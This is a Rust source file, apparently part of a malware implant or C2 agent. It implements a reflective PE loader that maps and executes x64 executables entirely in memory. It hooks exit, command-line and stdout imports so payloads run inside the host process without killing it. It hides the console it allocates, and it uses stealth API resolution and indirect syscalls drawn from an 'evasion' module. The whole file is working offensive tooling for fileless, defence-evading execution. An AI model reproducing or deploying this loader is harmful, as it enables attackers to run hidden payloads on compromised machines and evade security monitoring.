use std::ptr::null;
use windows_sys::Win32::Foundation::*;
use windows_sys::Win32::System::Threading::*;
use windows_sys::Win32::System::Memory::*;
use windows_sys::Win32::System::LibraryLoader::*;
use windows_sys::Win32::System::SystemServices::*;
use windows_sys::Win32::System::Pipes::*;
use windows_sys::Win32::System::Console::*;
use windows_sys::Win32::Security::*;
use windows_sys::Win32::UI::WindowsAndMessaging::*;

static mut GLOBAL_ARGS_W: *mut u16 = std::ptr::null_mut();
static mut GLOBAL_ARGS_A: *mut i8 = std::ptr::null_mut();
static G_PHANTOM_PIPE: core::sync::atomic::AtomicIsize = core::sync::atomic::AtomicIsize::new(0);
static G_MODULE_THREAD_ID: core::sync::atomic::AtomicU32 = core::sync::atomic::AtomicU32::new(0);

unsafe extern "system" fn get_std_handle_proxy(n_std_handle: u32) -> HANDLE {
    let current_tid = windows_sys::Win32::System::Threading::GetCurrentThreadId();
    let phantom_pipe = G_PHANTOM_PIPE.load(core::sync::atomic::Ordering::Relaxed);
    let module_tid = G_MODULE_THREAD_ID.load(core::sync::atomic::Ordering::Relaxed);

    if (n_std_handle == STD_OUTPUT_HANDLE || n_std_handle == STD_ERROR_HANDLE) && 
        phantom_pipe != 0 && current_tid == module_tid 
    {
        phantom_pipe as HANDLE
    } else {
        windows_sys::Win32::System::Console::GetStdHandle(n_std_handle)
    }
}

pub fn is_module_active() -> bool {
    G_MODULE_THREAD_ID.load(core::sync::atomic::Ordering::Relaxed) != 0
}

unsafe extern "system" fn get_command_line_w_proxy() -> *const u16 {
    if !GLOBAL_ARGS_W.is_null() { GLOBAL_ARGS_W } else { 
        // Fallback to real one if not set
        windows_sys::Win32::System::Environment::GetCommandLineW()
    }
}

unsafe extern "system" fn get_command_line_a_proxy() -> *const i8 {
    if !GLOBAL_ARGS_A.is_null() { GLOBAL_ARGS_A } else {
        // Fallback to real one
        windows_sys::Win32::System::Environment::GetCommandLineA() as _
    }
}

/// Proxy for process termination. Redirects to ExitThread to prevent module suicide.
unsafe extern "system" fn exit_thread_proxy(_code: u32) {
    windows_sys::Win32::System::Threading::ExitThread(0);
}

/// Reflectively loads and executes a PE image (EXE/DLL) entirely in the current process memory.
/// Returns the thread handle it created if successful (for monitoring) and optional pipe for output.
pub unsafe fn reflective_execute(pe: &[u8], capture_output: bool, args: &str) -> Result<(String, Option<HANDLE>), String> {
    let mut pe_ptr = pe.as_ptr();
    // ---- 1. Header Validation ----
    if pe.len() < 64 || r16(pe, 0) != 0x5A4D { 
        return Err("Invalid DOS signature".to_string()); 
    }
    let lf = r32(pe, 60) as usize;
    if lf + 264 > pe.len() || r32(pe, lf) != 0x4550 { 
        return Err("Invalid NT signature".to_string()); 
    }
    if r16(pe, lf + 24) != 0x20B { 
        return Err("Only PE32+ (x64) is supported".to_string()); 
    }

    let nsec = r16(pe, lf + 6) as usize;
    let optsz = r16(pe, lf + 20) as usize;
    let ep_rva = r32(pe, lf + 40) as usize;
    let img_base = r64(pe, lf + 48);
    let img_size = r32(pe, lf + 80) as usize;
    let hdr_size = r32(pe, lf + 84) as usize;

    let dd = lf + 136;
    let imp_rva = r32(pe, dd + 8) as usize;
    let rel_rva = r32(pe, dd + 40) as usize;
    let rel_sz  = r32(pe, dd + 44) as usize;

    // ---- 2. Memory Allocation ----
    crate::trace(&format!("[LOADER] Allocating {} bytes for image...", img_size));
    let base = VirtualAlloc(null(), img_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE) as *mut u8;
    if base.is_null() { 
        crate::trace("[LOADER] FATAL: VirtualAlloc failed.");
        return Err("Failed to allocate image memory".to_string()); 
    }
    crate::trace(&format!("[LOADER] Base allocated at 0x{:X}", base as usize));

    // ---- 3. Mapping ----
    std::ptr::copy_nonoverlapping(pe.as_ptr(), base, hdr_size.min(pe.len()));

    let sec_start = lf + 24 + optsz;
    for i in 0..nsec {
        let sh = sec_start + i * 40;
        let s_va  = r32(pe, sh + 12) as usize;
        let s_rsz = r32(pe, sh + 16) as usize;
        let s_rp  = r32(pe, sh + 20) as usize;
        if s_rsz == 0 || s_rp + s_rsz > pe.len() || s_va + s_rsz > img_size { continue; }
        std::ptr::copy_nonoverlapping(pe.as_ptr().add(s_rp), base.add(s_va), s_rsz);
    }
    crate::trace("[LOADER] Sections mapped.");

    // ---- 4. Base Relocations ----
    let delta = base as isize - img_base as isize;
    if delta != 0 && rel_sz > 0 && rel_rva > 0 {
        crate::trace(&format!("[LOADER] Applying relocations (Delta: 0x{:X})...", delta));
        let mut off = 0usize;
        while off + 8 <= rel_sz {
            let page_rva = *(base.add(rel_rva + off) as *const u32) as usize;
            let blk_sz   = *(base.add(rel_rva + off + 4) as *const u32) as usize;
            if blk_sz < 8 { break; }
            let n_entries = (blk_sz - 8) / 2;
            for j in 0..n_entries {
                let entry = *(base.add(rel_rva + off + 8 + j * 2) as *const u16);
                if entry >> 12 == 10 { // IMAGE_REL_BASED_DIR64
                    let p = base.add(page_rva + (entry & 0xFFF) as usize) as *mut i64;
                    *p = (*p).wrapping_add(delta as i64);
                }
            }
            off += blk_sz;
        }
    }

    // ---- 5. Resolve Imports ----
    if imp_rva > 0 {
        crate::trace("[LOADER] Resolving imports...");
        let mut desc = base.add(imp_rva);
        loop {
            let name_rva = *(desc.add(12) as *const u32) as usize;
            if name_rva == 0 { break; }

            let dll_name = std::ffi::CStr::from_ptr(base.add(name_rva) as _).to_str().unwrap_or("unknown");
            let h_dll = LoadLibraryA(base.add(name_rva));
            if h_dll == 0 { 
                crate::trace(&format!("[LOADER] WARNING: Failed to load DLL: {}", dll_name));
                desc = desc.add(20); 
                continue; 
            }

            let oft_rva = *(desc as *const u32) as usize;
            let ft_rva  = *(desc.add(16) as *const u32) as usize;
            let lookup   = if oft_rva != 0 { oft_rva } else { ft_rva };

            let mut idx = 0usize;
            loop {
                let thunk_ptr = base.add(lookup + idx * 8);
                let thunk = *(thunk_ptr as *const u64);
                if thunk == 0 { break; }

                let mut debug_name = String::new();
                let func = if thunk & (1u64 << 63) != 0 {
                    // Ordinal import
                    let ord = (thunk & 0xFFFF) as u32;
                    debug_name = format!("Ordinal #{}", ord);
                    GetProcAddress(h_dll, ord as *const u8).map(|f| f as *mut u8)
                } else {
                    let name_ptr = base.add(thunk as usize + 2) as *const i8;
                    let name_str = std::ffi::CStr::from_ptr(name_ptr).to_str().unwrap_or("");
                    debug_name = name_str.to_string();
                    
                    // IA-Hooking: The Lazarus Protocol (Modular Stability)
                    if name_str == "ExitProcess" || name_str == "TerminateProcess" || 
                       name_str == "CorExitProcess" || name_str == "RtlExitUserProcess" ||
                       name_str == "_exit" || name_str == "exit" || name_str == "abort" {
                        Some(exit_thread_proxy as *mut u8)
                    } else if name_str == "GetCommandLineW" {
                        // Specter Protocol: Argument Spoofing
                        Some(get_command_line_w_proxy as *mut u8)
                    } else if name_str == "GetCommandLineA" {
                        // Specter Protocol: Argument Spoofing
                        Some(get_command_line_a_proxy as *mut u8)
                    } else if name_str == "GetStdHandle" {
                        // Phantom Redirection: Output Hijacking
                        Some(get_std_handle_proxy as *mut u8)
                    } else {
                        // Priority 1: Manual resolution (Stealth)
                        match crate::evasion::api::get_proc_address_manual(h_dll as _, name_str) {
                            Some(f) => Some(f),
                            None => {
                                // Priority 2: Standard resolution (Stability Fallback)
                                GetProcAddress(h_dll, name_ptr as *const u8).map(|f| f as *mut u8)
                            }
                        }
                    }
                };

                if let Some(f) = func {
                    *(base.add(ft_rva + idx * 8) as *mut u64) = f as u64;
                } else {
                    crate::trace(&format!("[LOADER] FATAL: Unresolved import: {}::{}", dll_name, debug_name));
                    return Err(format!("Unresolved import in module: {}", debug_name));
                }
                idx += 1;
            }
            desc = desc.add(20);
        }
    }

    // ---- 6. Protections ----
    crate::trace("[LOADER] Setting memory protections...");
    for i in 0..nsec {
        let sh = sec_start + i * 40;
        let s_va  = r32(pe, sh + 12) as usize;
        let mut s_vsz = r32(pe, sh + 8) as usize;
        let chars  = r32(pe, sh + 36);
        if s_vsz == 0 { continue; }
        
        let prot = match (chars & 0x20000000 != 0, chars & 0x80000000 != 0) {
            (true, true)   => PAGE_EXECUTE_READWRITE,
            (true, false)  => PAGE_EXECUTE_READ,
            (false, true)  => PAGE_READWRITE,
            (false, false) => PAGE_READONLY,
        };
        let mut old = 0u32;
        let p_addr = base.add(s_va) as usize;
        unsafe {
            let _ = crate::evasion::syscalls::indirect_syscall_protect(&(p_addr as usize) as *const usize as *mut usize, &mut s_vsz, prot, &mut old);
        }
    }

    // ---- 7. Redirection (Oracle & Mirror Protocol) ----
    let mut h_pipe_read: Option<HANDLE> = None;
    let mut h_write_to_close: Option<HANDLE> = None;
    let mut h_orig_out: HANDLE = 0;
    let mut h_orig_err: HANDLE = 0;

    if capture_output {
        crate::trace("[LOADER] Configuring output capture...");
        // Save original handles to restore them later
        h_orig_out = GetStdHandle(STD_OUTPUT_HANDLE);
        h_orig_err = GetStdHandle(STD_ERROR_HANDLE);

        // Prepare spoofed arguments for Specter Protocol
        // We leak these because they must live as long as the module thread
        let full_cmd = format!("module.exe {}\0", args); 
        let wide_cmd: Vec<u16> = full_cmd.encode_utf16().collect();
        GLOBAL_ARGS_W = Box::into_raw(wide_cmd.into_boxed_slice()) as *mut u16;
        GLOBAL_ARGS_A = std::ffi::CString::new(full_cmd).unwrap().into_raw();

        // Mirror Protocol: Ensure a console exists for the module to speak into
        let mut console_allocated = false;
        if GetConsoleWindow() == 0 {
            if AllocConsole() != 0 {
                console_allocated = true;
                // Hide the console immediately
                ShowWindow(GetConsoleWindow(), SW_HIDE);
            }
        }

        let mut h_write: HANDLE = 0;
        let mut h_read: HANDLE = 0;
        let mut sa = SECURITY_ATTRIBUTES {
            nLength: std::mem::size_of::<SECURITY_ATTRIBUTES>() as u32,
            lpSecurityDescriptor: std::ptr::null_mut(),
            bInheritHandle: 1, // Inherit handle for child threads
        };

        if CreatePipe(&mut h_read, &mut h_write, &mut sa, 0) != 0 {
            // Phantom Redirection: Set the global pipe for the proxy
            G_PHANTOM_PIPE.store(h_write as isize, core::sync::atomic::Ordering::Relaxed);
            
            h_pipe_read = Some(h_read);
            h_write_to_close = Some(h_write);
        }
    }

    // ---- 8. Threaded Execution ----
    type TFn = unsafe extern "system" fn(*mut std::ffi::c_void) -> u32;
    let entry_addr = base.add(ep_rva);
    crate::trace(&format!("[LOADER] Calling EntryPoint at 0x{:X}", entry_addr as usize));
    let entry: TFn = std::mem::transmute(entry_addr);
    
    // We create a thread to run the module so it doesn't block the main agent loop
    let mut tid: u32 = 0;
    let h = CreateThread(std::ptr::null(), 0, Some(entry), std::ptr::null(), 0, &mut tid);
    if h == 0 {
        crate::trace("[LOADER] FATAL: Failed to spawn module thread.");
        return Err("Failed to spawn module thread".to_string());
    }
    crate::trace(&format!("[LOADER] Module thread spawned (TID: {}). SUCCESS.", tid));
    G_MODULE_THREAD_ID.store(tid, core::sync::atomic::Ordering::Relaxed);

    // Cleanup Protocol: In background, wait for module to finish then cleanup handles
    if let Some(h_write_val) = h_write_to_close {
        std::thread::spawn(move || {
            unsafe {
                WaitForSingleObject(h, INFINITE);
                crate::trace(&format!("[LOADER] Module thread {} finished.", tid));
                
                // Clear the phantom pipe and thread ID after the module thread finishes
                G_PHANTOM_PIPE.store(0, core::sync::atomic::Ordering::Relaxed);
                G_MODULE_THREAD_ID.store(0, core::sync::atomic::Ordering::Relaxed);
                
                // Close the write end of the pipe. This triggers EOF in the watcher thread.
                CloseHandle(h_write_val);
                CloseHandle(h);
            }
        });
    } else {
        // Returning immediately to keep the agent responsive.
        CloseHandle(h);
    }

    Ok(("[*] Module thread successfully spawned in memory.".to_string(), h_pipe_read))
}

#[inline(always)]
fn r16(d: &[u8], o: usize) -> u16 { u16::from_le_bytes([d[o], d[o+1]]) }
#[inline(always)]
fn r32(d: &[u8], o: usize) -> u32 { u32::from_le_bytes([d[o], d[o+1], d[o+2], d[o+3]]) }
#[inline(always)]
fn r64(d: &[u8], o: usize) -> u64 {
    u64::from_le_bytes([d[o],d[o+1],d[o+2],d[o+3],d[o+4],d[o+5],d[o+6],d[o+7]])
}
